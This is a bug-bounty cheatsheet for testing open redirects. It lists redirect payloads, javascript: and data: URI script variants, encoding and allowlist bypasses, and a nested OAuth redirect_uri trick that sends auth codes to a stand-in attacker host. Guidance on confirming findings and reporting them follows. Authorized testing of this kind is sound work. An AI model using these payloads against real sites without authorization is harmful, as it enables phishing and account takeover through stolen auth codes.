<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# Open redirect payload cheatsheet

## When to use

Test every parameter or path that takes a destination: login and logout, SSO and
OAuth callbacks, checkout and payment returns, share links, download proxies,
and saved-homepage settings. Alone it is Low, but a redirect on the OAuth
redirect_uri path can become auth-code theft and account takeover.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Query parameter | `?next=`, `?url=`, `?returnTo=` with external host | `Location:` points off-site |
| Path segment | `/redirect/https://bf71337.oob.example/` | 3xx to the external host |
| OAuth `redirect_uri` | Trusted-origin URL with a nested redirect | Auth code lands on your host |
| JS sink | hash or search value assigned to `location` | Browser navigates off-site |
| Server-side fetch | redirect followed by a proxy or fetcher | Internal SSRF response or callback |
| Form action or meta refresh | attacker URL in action or content | Browser navigation |

## Canary

Use a host you control with a per-test label: `bf71337.oob.example`. Put the
same label in the path so the server log and your callback log agree. Do not use
a generic example domain; a triager cannot confirm control and may treat the
finding as theoretical.

## Minimal payloads

```text
https://bf71337.oob.example/
//bf71337.oob.example/
/\bf71337.oob.example/
https://target.example@bf71337.oob.example/
https://target.example.bf71337.oob.example/
https://bf71337.oob.example#@target.example
```

```text
javascript:location='https://bf71337.oob.example/'
data:text/html,<script>location='https://bf71337.oob.example/'</script>
```

Nested OAuth test:
`redirect_uri=https://target.example/cb%3Fnext%3D%2F%2Fbf71337.oob.example`

## Encoding and bypasses

| Filter | Variant |
|---|---|
| `//` blocked | `\/\/`, `%2F%2F`, `////`, `\\` |
| scheme allowlist | `https:bf71337.oob.example`, full URL encode |
| domain allowlist | `target.example.bf71337.oob.example`, `target.example@bf71337.oob.example` |
| dot blocked | `%E3%80%82` ideographic stop, `%00` in legacy stacks |
| path only | `..%2F..%2F%2Fbf71337.oob.example` |
| parameter pollution | `?next=target.example&next=bf71337.oob.example` |
| CRLF or header filter | `java%0d%0ascript:` |
| JS validation | fragment `#` tricks, case variation in scheme |

## Confirmation

The proof is the resource the user lands on, not the status code. Show the
`Location:` header value, a real browser reaching your host at the unique path,
or an OAuth flow where the authorization code is delivered to your listener.
Include the control: the same request with a benign same-origin destination,
which must redirect there, and a request with the parameter removed.

## False positives and traps

1. A 302 to a fixed login page is not an open redirect; read the `Location`.
2. The header contains your string but the browser refuses it. Prove navigation
   in a browser for JS and scheme variants.
3. `target.example@bf71337.oob.example` is yours only if the client parses the
   host that way; verify with the parser the victim uses.
4. A reflected URL in the body or a JS string is not execution.
5. `curl -L` hides the 302 and lands on an error page. Use `--max-redirs 0`.
6. OAuth redirect_uri matching can be exact. Report the chain only after the
   full flow delivers the code to your host.
7. Forcing login is fixation only if the same session is reused afterwards.

## Write-back

```bash
hx coverage set --class open-redirect --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

A new endpoint goes to `hx op add --method <M> --url '<URL>' --auth <identity>`.
Medium or above: `hx finding add ...` then `hx report new --finding <F-ID>`.
